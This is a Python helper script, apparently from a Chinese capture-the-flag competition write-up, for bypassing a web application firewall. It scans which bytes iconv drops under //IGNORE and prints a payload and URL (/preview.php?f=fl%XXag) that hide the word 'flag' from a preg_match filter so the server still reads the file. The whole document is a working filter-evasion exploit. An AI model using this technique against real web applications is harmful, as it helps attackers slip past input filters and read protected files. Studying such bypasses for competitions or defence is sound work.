#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MediaDrive iconv 绕过扫描器 —— 第三届「长城杯」防护赛半决赛 AWDP-Web

来源：先知社区 BR《CISCN&长城杯 2026分区赛区 AWDP-Web》
      https://xz.aliyun.com/news/91823

用途：遍历 0x00-0xFF，找出在 iconv 从 ORI_ENC 到 GOAL_ENC 且带 //IGNORE 时
      会被丢弃的字节。把这些字节插入 'flag' 中间，可让 WAF 的 preg_match
      看不到连续 'flag'，而 iconv 之后又还原成 'flag'。

用法：
    python scan_ignore.py                 # 默认 UTF-7 -> UTF-8
    python scan_ignore.py UTF-7 UTF-8
"""

import subprocess
import sys


def scan(ori_enc: str, goal_enc: str):
    """逐个字节测试，返回被 //IGNORE 丢弃的字节列表"""
    ignored = []
    for b in range(0x100):
        ch = bytes([b])
        try:
            p = subprocess.run(
                ["iconv", "-f", ori_enc, "-t", goal_enc + "//IGNORE"],
                input=ch,
                capture_output=True,
                timeout=3,
            )
        except FileNotFoundError:
            print("[-] 找不到 iconv 命令（Windows 可用 WSL / git-bash）", file=sys.stderr)
            return []
        except Exception as e:
            print(f"[!] {b:02x} {e}", file=sys.stderr)
            continue
        out = p.stdout
        # 空输出 => 该字节被 //IGNORE 吃掉
        if out == b"" or out == b"\x00":
            ignored.append(b)
    return ignored


def main():
    ori = sys.argv[1] if len(sys.argv) > 1 else "UTF-7"
    goal = sys.argv[2] if len(sys.argv) > 2 else "UTF-8"
    print(f"[*] iconv -f {ori} -t {goal}//IGNORE")

    ignored = scan(ori, goal)
    if not ignored:
        print("[-] 未找到被忽略的字节")
        return

    print(f"[+] 被 //IGNORE 丢弃的字节（{len(ignored)} 个）：")
    for b in ignored:
        print(f"    {b:02x}")

    # 给一个可直接用的 payload 示例
    drop = bytes([ignored[0]])
    waf_visible = b"fl" + drop + b"ag"          # preg_match 看不到连续的 flag
    after_iconv = b"flag"                        # iconv 之后变回 flag
    print()
    print("[*] 示例 payload：")
    print(f"    WAF 看到的（$rawPath）: {waf_visible!r}")
    print(f"    iconv 之后的（实际读）: {after_iconv!r}")
    print(f"    URL 编码: /preview.php?f=fl%{ignored[0]:02X}ag")


if __name__ == "__main__":
    main()
